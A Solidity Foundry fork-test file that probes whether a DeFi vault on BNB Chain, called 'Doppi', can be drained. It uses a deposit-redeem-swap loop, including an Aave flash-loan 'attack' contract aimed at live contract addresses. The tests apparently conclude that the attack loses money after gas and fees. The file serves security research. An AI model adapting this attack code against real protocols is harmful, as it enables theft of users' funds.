// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
}
interface IDoppiRouter {
    function deposit(address _asset, uint256 _amount) external returns (uint256 shares);
    function redeem(uint256 _shares) external returns (uint256 assetsA, uint256 assetsB);
    function getWithdrawableAmount(address user) external view returns (uint256 maxWithdrawable);
}
interface IDoppiLP {
    function getPrice() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function totalAssetsInAssetA() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}
interface IPancakeV3Router {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}
interface IAggregatorV3 {
    function latestRoundData() external view returns (uint80,int256,uint256,uint256,uint80);
}
interface IAavePool {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
}

contract ArbBot {
    address constant USDT=0x55d398326f99059fF775485246999027B3197955;
    address constant BTCB=0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c;
    address constant ROUTER=0xE3aA45a906e19Ca2cE501eb6932f45832d30fc81;
    address constant PCS=0x13f4EA83D0bd40E75C8222255bc855a974568Dd4;
    address constant LP=0x9CaA7f14aafC28Ab6e3e2b47362211c1862D30C6;

    constructor() {
        IERC20(USDT).approve(ROUTER, type(uint256).max);
        IERC20(LP).approve(ROUTER, type(uint256).max);
        IERC20(BTCB).approve(PCS, type(uint256).max);
    }
    function run(uint256 depositAmount) external returns (uint256 profit, uint256 gasUsed, uint256 btcOut, uint256 swapOut) {
        uint256 g0 = gasleft();
        uint256 a0 = IERC20(USDT).balanceOf(address(this));
        uint256 shares = IDoppiRouter(ROUTER).deposit(USDT, depositAmount);
        for (uint256 i = 0; i < 6 && shares > 0; i++) {
            uint256 maxSh = IDoppiRouter(ROUTER).getWithdrawableAmount(address(this));
            if (maxSh == 0) break;
            if (maxSh > shares) maxSh = shares;
            (, uint256 bOut) = IDoppiRouter(ROUTER).redeem(maxSh);
            btcOut += bOut;
            shares = IERC20(LP).balanceOf(address(this));
        }
        uint256 bBal = IERC20(BTCB).balanceOf(address(this));
        if (bBal > 0) {
            swapOut = IPancakeV3Router(PCS).exactInputSingle(
                IPancakeV3Router.ExactInputSingleParams({
                    tokenIn: BTCB, tokenOut: USDT, fee: 500, recipient: address(this),
                    amountIn: bBal, amountOutMinimum: 0, sqrtPriceLimitX96: 0
                })
            );
        }
        uint256 a1 = IERC20(USDT).balanceOf(address(this));
        profit = a1 > a0 ? a1 - a0 : 0;
        gasUsed = g0 - gasleft();
    }
}

contract AaveFlashBot {
    address constant USDT=0x55d398326f99059fF775485246999027B3197955;
    address constant BTCB=0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c;
    address constant ROUTER=0xE3aA45a906e19Ca2cE501eb6932f45832d30fc81;
    address constant PCS=0x13f4EA83D0bd40E75C8222255bc855a974568Dd4;
    address constant LP=0x9CaA7f14aafC28Ab6e3e2b47362211c1862D30C6;
    address constant AAVE=0x6807dc923806fE8Fd134338EABCA509979a7e0cB;
    uint256 public gross;
    uint256 public premiumPaid;
    bool public deposited;
    function attack(uint256 amount) external {
        IAavePool(AAVE).flashLoanSimple(address(this), USDT, amount, "", 0);
    }
    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata) external returns (bool) {
        require(msg.sender == AAVE, "not aave");
        require(asset == USDT, "asset");
        deposited = true;
        IERC20(USDT).approve(ROUTER, type(uint256).max);
        IERC20(LP).approve(ROUTER, type(uint256).max);
        IERC20(BTCB).approve(PCS, type(uint256).max);
        uint256 a0 = IERC20(USDT).balanceOf(address(this));
        uint256 shares = IDoppiRouter(ROUTER).deposit(USDT, amount);
        for (uint256 i = 0; i < 6 && shares > 0; i++) {
            uint256 maxSh = IDoppiRouter(ROUTER).getWithdrawableAmount(address(this));
            if (maxSh == 0) break;
            if (maxSh > shares) maxSh = shares;
            IDoppiRouter(ROUTER).redeem(maxSh);
            shares = IERC20(LP).balanceOf(address(this));
        }
        uint256 bBal = IERC20(BTCB).balanceOf(address(this));
        if (bBal > 0) {
            IPancakeV3Router(PCS).exactInputSingle(
                IPancakeV3Router.ExactInputSingleParams({
                    tokenIn: BTCB, tokenOut: USDT, fee: 500, recipient: address(this),
                    amountIn: bBal, amountOutMinimum: 0, sqrtPriceLimitX96: 0
                })
            );
        }
        uint256 a1 = IERC20(USDT).balanceOf(address(this));
        gross = a1 - a0; // after deposit/redemption/swap before fee repayment (a0 included borrowed amount)
        premiumPaid = premium;
        IERC20(USDT).approve(AAVE, amount + premium);
        return true;
    }
}

contract DoppiFreshForkTest is Test {
    receive() external payable {}
    address constant USDT=0x55d398326f99059fF775485246999027B3197955;
    address constant BTCB=0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c;
    address constant LP=0x9CaA7f14aafC28Ab6e3e2b47362211c1862D30C6;
    address constant ROUTER=0xE3aA45a906e19Ca2cE501eb6932f45832d30fc81;
    address constant FEED_BTC=0x264990fbd0A4796A3E3d8E37C4d5F87a3aCa5Ebf;
    address constant FEED_BNB=0x0567F2323251f0Aab15c8dFb1967E4e8A7D42aeE;
    address constant BAL_VAULT=0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address constant AAVE=0x6807dc923806fE8Fd134338EABCA509979a7e0cB;
    uint256 constant GAS_PRICE = 50_000_000; // live eth_gasPrice at pin = 0.05 gwei
    uint256 constant PIN = 141275895;
    ArbBot bot;
    uint256 startUSDT;

    function setUp() public {
        vm.createSelectFork(vm.envString("BSC_RPC"), PIN);
        vm.txGasPrice(GAS_PRICE);
        bot = new ArbBot();
        startUSDT = 0;
    }

    function _logState() internal view {
        (,int256 btcAns,,uint256 btcUpd,) = IAggregatorV3(FEED_BTC).latestRoundData();
        (,int256 bnbAns,,,) = IAggregatorV3(FEED_BNB).latestRoundData();
        console2.log("block", block.number);
        console2.log("timestamp", block.timestamp);
        console2.log("lp oracle price (8dec)", IDoppiLP(LP).getPrice());
        console2.log("lp USDT", IERC20(USDT).balanceOf(LP));
        console2.log("lp BTCB", IERC20(BTCB).balanceOf(LP));
        console2.log("lp totalAssetsInAssetA", IDoppiLP(LP).totalAssetsInAssetA());
        console2.log("lp totalSupply", IDoppiLP(LP).totalSupply());
        console2.log("chainlink BTC/USD 8dec", uint256(btcAns));
        console2.log("feedAge", block.timestamp - btcUpd);
        console2.log("BNB/USD 8dec", uint256(bnbAns));
    }

    function _runAt(uint256 D) internal {
        deal(USDT, address(bot), D);
        startUSDT = IERC20(USDT).balanceOf(address(bot));
        _logState();
        uint256 lpT0 = IERC20(USDT).balanceOf(LP);
        uint256 lpT1 = IERC20(BTCB).balanceOf(LP);
        (uint256 profit, uint256 gasUsed, uint256 btcOut, uint256 swapOut) = bot.run(D);
        uint256 endUSDT = IERC20(USDT).balanceOf(address(bot));
        uint256 lpT2 = IERC20(USDT).balanceOf(LP);
        uint256 lpT3 = IERC20(BTCB).balanceOf(LP);
        (,int256 bnbAns,,,) = IAggregatorV3(FEED_BNB).latestRoundData();
        uint256 totalGas = gasUsed + 50_000;
        uint256 gasWei = totalGas * GAS_PRICE;
        uint256 gasUsd8 = (gasWei * uint256(bnbAns)) / 1e18;
        uint256 profitUsd8 = (profit * 1e8) / 1e18;
        console2.log("deposit USDT", D);
        console2.log("profit USDT wei", profit);
        console2.log("attacker end USDT", endUSDT);
        console2.log("btcOut", btcOut);
        console2.log("swapOut USDT", swapOut);
        console2.log("bot gasUsed", gasUsed);
        console2.log("lp USDT delta", int256(lpT2)-int256(lpT0));
        console2.log("lp BTCB delta", int256(lpT3)-int256(lpT1));
        console2.log("gasCost USD8", gasUsd8);
        console2.log("profit USD8", profitUsd8);
        console2.log("net USD8 (profit - gas)", int256(profitUsd8) - int256(gasUsd8));
        assertEq(endUSDT, startUSDT + profit);
        if (profitUsd8 > gasUsd8) console2.log("NET POSITIVE tiny");
        else console2.log("NET NEGATIVE after gas");
    }

    function test_fresh_D500() public { _runAt(500 ether); }
    function test_fresh_D1000() public { _runAt(1_000 ether); }
    function test_fresh_D10000() public { _runAt(10_000 ether); }
    function test_fresh_D100000() public { _runAt(100_000 ether); }
    function test_fresh_D1000000() public { _runAt(1_000_000 ether); }

    function test_noSwapNegativeControl() public {
        deal(USDT, address(this), 1_000 ether);
        uint256 beforeUsdt = IERC20(USDT).balanceOf(address(this));
        // direct deposit + redeem as this test contract, no swap
        IERC20(USDT).approve(ROUTER, type(uint256).max);
        IERC20(LP).approve(ROUTER, type(uint256).max);
        uint256 shares = IDoppiRouter(ROUTER).deposit(USDT, 1_000 ether);
        uint256 btcBefore = IERC20(BTCB).balanceOf(address(this));
        uint256 aOut; uint256 bOut;
        for (uint256 i = 0; i < 6 && shares > 0; i++) {
            uint256 maxSh = IDoppiRouter(ROUTER).getWithdrawableAmount(address(this));
            if (maxSh == 0) break;
            if (maxSh > shares) maxSh = shares;
            (uint256 aa, uint256 bb) = IDoppiRouter(ROUTER).redeem(maxSh);
            aOut += aa; bOut += bb;
            shares = IERC20(LP).balanceOf(address(this));
        }
        uint256 price = IDoppiLP(LP).getPrice();
        uint256 valBtc = bOut * price / 1e8;
        uint256 oracleTotal = aOut + valBtc;
        console2.log("noSwap aOut", aOut);
        console2.log("noSwap bOut", bOut);
        console2.log("noSwap oracle value of bOut", valBtc);
        console2.log("noSwap oracleTotal vs 1000e18", oracleTotal);
        assertTrue(btcBefore == 0);
        assertLe(oracleTotal, 1_000 ether); // no oracle-value gain without DEX basis
        assertEq(beforeUsdt, 1_000 ether);
        // gas means this is strictly negative
    }

    function test_aaveFlashLoan_1000USDT_negative() public {
        AaveFlashBot fb = new AaveFlashBot();
        deal(USDT, address(fb), 1 ether); // 1 USDT buffer so repayment can settle
        uint256 startBal = IERC20(USDT).balanceOf(address(fb));
        console2.log("Aave USDT aToken liquidity", IERC20(USDT).balanceOf(0xa9251ca9DE909CB71783723713B21E4233fbf1B1));
        console2.log("Aave premium total bps", uint256(5));
        console2.log("Pancake V3 pool USDT", IERC20(USDT).balanceOf(0x46Cf1cF8c69595804ba91dFdd8d6b960c9B0a7C4));
        console2.log("Balancer Vault USDT (wei)", IERC20(USDT).balanceOf(BAL_VAULT));
        vm.recordLogs();
        fb.attack(1_000 ether);
        uint256 endBal = IERC20(USDT).balanceOf(address(fb));
        console2.log("flashloan gross basis USDT wei", fb.gross());
        console2.log("flashloan premium USDT wei", fb.premiumPaid());
        console2.log("flashloan start balance", startBal);
        console2.log("flashloan end balance", endBal);
        console2.log("flashloan delta (negative = loss)", int256(endBal) - int256(startBal));
        assertTrue(fb.deposited());
        assertEq(fb.premiumPaid(), 0.5 ether); // 5 bps of 1000 USDT
        assertLt(endBal, startBal); // net loss vs fee
    }
}
